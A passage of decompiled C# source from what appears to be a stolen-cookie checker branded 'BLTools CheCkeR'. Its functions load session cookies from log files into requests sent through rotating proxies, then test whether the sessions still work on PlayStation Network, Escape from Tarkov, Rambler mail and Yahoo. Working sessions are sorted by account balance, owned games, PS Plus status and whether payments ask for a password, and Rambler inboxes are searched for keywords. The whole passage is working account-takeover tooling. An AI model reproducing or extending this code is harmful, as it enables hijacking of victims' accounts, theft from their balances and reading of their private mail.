											"\r\n"
										});
									}), Array.Empty<object>());
									if (MainWindow.psn_sfl)
									{
										this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[",
											balance,
											" ",
											cur,
											"] [",
											games,
											" games] ",
											folder
										}));
										string text5 = string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[",
											balance,
											" ",
											cur,
											"] [",
											games,
											" games] ",
											folder,
											"\\[BLTools] CheCkeR"
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text5))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text5);
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											text5,
											"\\[",
											balance,
											" ",
											cur,
											"] [",
											games,
											" games].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nBalance: ",
											balance,
											" ",
											cur,
											" | Games: ",
											games,
											" | PSPlus: ",
											psplus,
											" | Ask for a password when Paying: ",
											pass,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											text5,
											"\\cookies_",
											balance,
											" ",
											cur,
											".txt"
										}), text);
									}
								}
								string text6 = this.resfold + "\\PSN Cookies";
								if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text6))
								{
									Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text6);
								}
								Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
								{
									this.PathToFolder,
									"\\",
									text6,
									"\\[",
									balance,
									" ",
									cur,
									"] [",
									games,
									" games] [psplus ",
									psplus,
									"].txt"
								}), text);
								if (balance == "0.00")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\NoBalance.txt", string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										balance,
										" ",
										cur,
										" | Games: ",
										games,
										" | PSPlus: ",
										psplus,
										" | Ask for a password when Paying: ",
										pass,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								else
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Balance.txt", string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										balance,
										" ",
										cur,
										" | Games: ",
										games,
										" | PSPlus: ",
										psplus,
										" | Ask for a password when Paying: ",
										pass,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Balance\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Balance\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\Balance\\[",
										balance,
										" ",
										cur,
										"] [",
										games,
										" games].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										balance,
										" ",
										cur,
										" | Games: ",
										games,
										" | PSPlus: ",
										psplus,
										" | Ask for a password when Paying: ",
										pass,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (games == "0")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\NoGames.txt", string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										balance,
										" ",
										cur,
										" | Games: ",
										games,
										" | PSPlus: ",
										psplus,
										" | Ask for a password when Paying: ",
										pass,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								else
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Games.txt", string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										balance,
										" ",
										cur,
										" | Games: ",
										games,
										" | PSPlus: ",
										psplus,
										" | Ask for a password when Paying: ",
										pass,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Games\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Games\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\Games\\[",
										balance,
										" ",
										cur,
										"] [",
										games,
										" games].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										balance,
										" ",
										cur,
										" | Games: ",
										games,
										" | PSPlus: ",
										psplus,
										" | Ask for a password when Paying: ",
										pass,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (psplus == "true")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\PSPlus.txt", string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										balance,
										" ",
										cur,
										" | Games: ",
										games,
										" | PSPlus: ",
										psplus,
										" | Ask for a password when Paying: ",
										pass,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\PSPlus\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\PSPlus\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\PSPlus\\[",
										balance,
										" ",
										cur,
										"] [",
										games,
										" games].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										balance,
										" ",
										cur,
										" | Games: ",
										games,
										" | PSPlus: ",
										psplus,
										" | Ask for a password when Paying: ",
										pass,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (pass == "false")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\NoPassPay.txt", string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										balance,
										" ",
										cur,
										" | Games: ",
										games,
										" | PSPlus: ",
										psplus,
										" | Ask for a password when Paying: ",
										pass,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\NoPassPay\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\NoPassPay\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\NoPassPay\\[",
										balance,
										" ",
										cur,
										"] [",
										games,
										" games].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										balance,
										" ",
										cur,
										" | Games: ",
										games,
										" | PSPlus: ",
										psplus,
										" | Ask for a password when Paying: ",
										pass,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.psnCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x0600002D RID: 45 RVA: 0x00025CA4 File Offset: 0x00023EA4
		private string TarkovChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:96.0) Gecko/20100101 Firefox/96.0";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && text2.Split(new char[]
									{
										'\t'
									})[0].Contains("escapefromtarkov.com") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.tarkov_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ContainsKey("user_remember[token]") || !httpRequest.Cookies.ContainsKey("user_remember[id]"))
						{
							result = "false";
							break;
						}
						string id = MainWindow.Pars(httpRequest.Cookies.ToString() + ";", "user_remember[id]=", ";", 0);
						httpRequest.AllowAutoRedirect = true;
						httpRequest.AddHeader(HttpHeader.Accept, "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8");
						string text3 = httpRequest.Get("https://www.escapefromtarkov.com/?lang-en", null).ToString();
						if (text3.Contains("\"access denied\""))
						{
							this.errorCounter++;
							if (num == this.errcount)
							{
								this.cookiesCounter++;
								result = "false";
								break;
							}
							num++;
							if (proxy != "")
							{
								proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
							}
						}
						else
						{
							if (text3.Contains("<a href=\"/logout\""))
							{
								string text4 = this.resfold + "\\Tarkov";
								if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4))
								{
									Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4);
								}
								if (this.soft)
								{
									base.Dispatcher.Invoke(new MethodInvoker(delegate()
									{
										System.Windows.Controls.TextBox textBox = this.textBox11;
										textBox.Text = textBox.Text + "[Tarkov] : ID: " + id + "\r\n";
									}), Array.Empty<object>());
									if (MainWindow.tarkov_sfl)
									{
										this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\",
											folder
										}));
										string text5 = string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\",
											folder,
											"\\[BLTools] CheCkeR"
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text5))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text5);
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(text5 + "\\[" + id + "].txt", string.Concat(new string[]
										{
											link,
											"\r\nID: ",
											id,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
								}
								string text6 = this.resfold + "\\Tarkov Cookies";
								if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text6))
								{
									Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text6);
								}
								Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
								{
									this.PathToFolder,
									"\\",
									text6,
									"\\[",
									id,
									"].txt"
								}), text);
								this.cookiesCounter++;
								this.valideCounter++;
								this.tarkovCounter++;
								result = "true";
								break;
							}
							this.cookiesCounter++;
							result = "false";
							break;
						}
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x0600002E RID: 46 RVA: 0x00026600 File Offset: 0x00024800
		private string RamblerChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:96.0) Gecko/20100101 Firefox/96.0";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && text2.Split(new char[]
									{
										'\t'
									})[0].Contains("rambler.ru") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.rambler_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ContainsKey("rsid") && !httpRequest.Cookies.ContainsKey("rlogin") && !httpRequest.Cookies.ContainsKey("rccid") && !httpRequest.Cookies.ContainsKey("rchainid"))
						{
							result = "false";
							break;
						}
						httpRequest.AllowAutoRedirect = true;
						httpRequest.AddHeader(HttpHeader.Accept, "application/json");
						string[] separator = new string[]
						{
							";"
						};
						string[] array4 = MainWindow.searchQ3.Split(separator, StringSplitOptions.RemoveEmptyEntries);
						string text3 = string.Empty;
						httpRequest.AddHeader("X-Rambler-Mail-Client-Type", "web");
						httpRequest.AddHeader("X-Rambler-Mail-Client-Version", "2.9.6");
						httpRequest.AddHeader("X-Rambler-Mail-Method", "Rambler::Mail::get_folder_messages");
						text3 = httpRequest.Post("https://mail.rambler.ru/api/v2", "{\"method\":\"Rambler::Mail::get_folder_messages\",\"params\":[{\"folder.name\":\"INBOX\",\"folder.offset\":0,\"folder.elements\":30,\"folder.sortorder\":\"D\",\"filter\":{\"text\":\"rambler.ru\"}}],\"id\":\"1643923588261\",\"rpc\":\"2.0\"}", "application/json").ToString();
						if (text3.Contains("\"status\":\"OK\""))
						{
							string text4 = this.resfold + "\\Rambler.ru";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4);
							}
							string text5 = this.resfold + "\\Rambler.ru Cookies";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text5))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text5);
							}
							string latters = string.Empty;
							string text6 = MainWindow.Pars(text3, "\"to\":[[\"", "\"", 0);
							string email = MainWindow.Pars(text3, "\"to\":[[\"" + text6 + "\",\"", "\",\"", 0);
							email = email + "@" + MainWindow.Pars(text3, string.Concat(new string[]
							{
								"\"to\":[[\"",
								text6,
								"\",\"",
								email,
								"\",\""
							}), "\"]]", 0);
							for (int i = 0; i < array4.Length; i++)
							{
								httpRequest.AddHeader("X-Rambler-Mail-Client-Type", "web");
								httpRequest.AddHeader("X-Rambler-Mail-Client-Version", "2.9.6");
								httpRequest.AddHeader("X-Rambler-Mail-Method", "Rambler::Mail::get_folder_messages");
								text3 = httpRequest.Post("https://mail.rambler.ru/api/v2", "{\"method\":\"Rambler::Mail::get_folder_messages\",\"params\":[{\"folder.name\":\"INBOX\",\"folder.offset\":0,\"folder.elements\":30,\"folder.sortorder\":\"D\",\"filter\":{\"text\":\"" + array4[i] + "\"}}],\"id\":\"1643923588261\",\"rpc\":\"2.0\"}", "application/json").ToString();
								string text7;
								if (text3.Contains("\"total_elements\":"))
								{
									text7 = MainWindow.Pars(text3, "\"total_elements\":", ",", 0);
								}
								else
								{
									text7 = "0";
								}
								if (text7 != "0")
								{
									latters = string.Concat(new string[]
									{
										latters,
										"[",
										text7,
										" ",
										array4[i],
										"] | "
									});
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\",
										array4[i]
									})))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\",
											array4[i]
										}));
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\",
										array4[i],
										"\\[",
										text7,
										" ",
										array4[i],
										"] [",
										email,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nEmail: ",
										email,
										"\r\n",
										latters,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text5,
										"\\",
										array4[i]
									})))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text5,
											"\\",
											array4[i]
										}));
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text5,
										"\\",
										array4[i],
										"\\[",
										text7,
										" ",
										array4[i],
										"] [",
										email,
										"].txt"
									}), text);
								}
							}
							if (this.soft)
							{
								if (latters == "")
								{
									Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text5,
										"\\[0] [",
										email,
										"].txt"
									}), text);
								}
								else
								{
									base.Dispatcher.Invoke(new MethodInvoker(delegate()
									{
										System.Windows.Controls.TextBox textBox = this.textBox11;
										textBox.Text = string.Concat(new string[]
										{
											textBox.Text,
											"[Rambler.ru] : Email: ",
											email,
											" | ",
											latters,
											"\r\n"
										});
									}), Array.Empty<object>());
									if (MainWindow.rambler_sfl)
									{
										this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\",
											latters.Replace(" | ", " "),
											"[",
											email,
											"] ",
											folder
										}));
										string text8 = string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\",
											latters.Replace(" | ", " "),
											"[",
											email,
											"] ",
											folder,
											"\\[BLTools] CheCkeR"
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text8))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text8);
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											text8,
											"\\",
											latters.Replace(" | ", " "),
											"[",
											email,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nEmail: ",
											email,
											"\r\n",
											latters,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Found"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Found");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\Found\\",
										latters.Replace(" | ", " "),
										"[",
										email,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nEmail: ",
										email,
										"\r\n",
										latters,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Found.txt", string.Concat(new string[]
									{
										link,
										"\r\n\tEmail: ",
										email,
										"\r\n",
										latters,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text5,
										"\\",
										latters.Replace(" | ", " "),
										"[",
										email,
										"].txt"
									}), text);
								}
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.ramblerCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x0600002F RID: 47 RVA: 0x00027554 File Offset: 0x00025754
		private string YahooChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:96.0) Gecko/20100101 Firefox/96.0";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && text2.Split(new char[]
									{
										'\t'
									})[0].Contains(".yahoo.com") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.yahoo_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
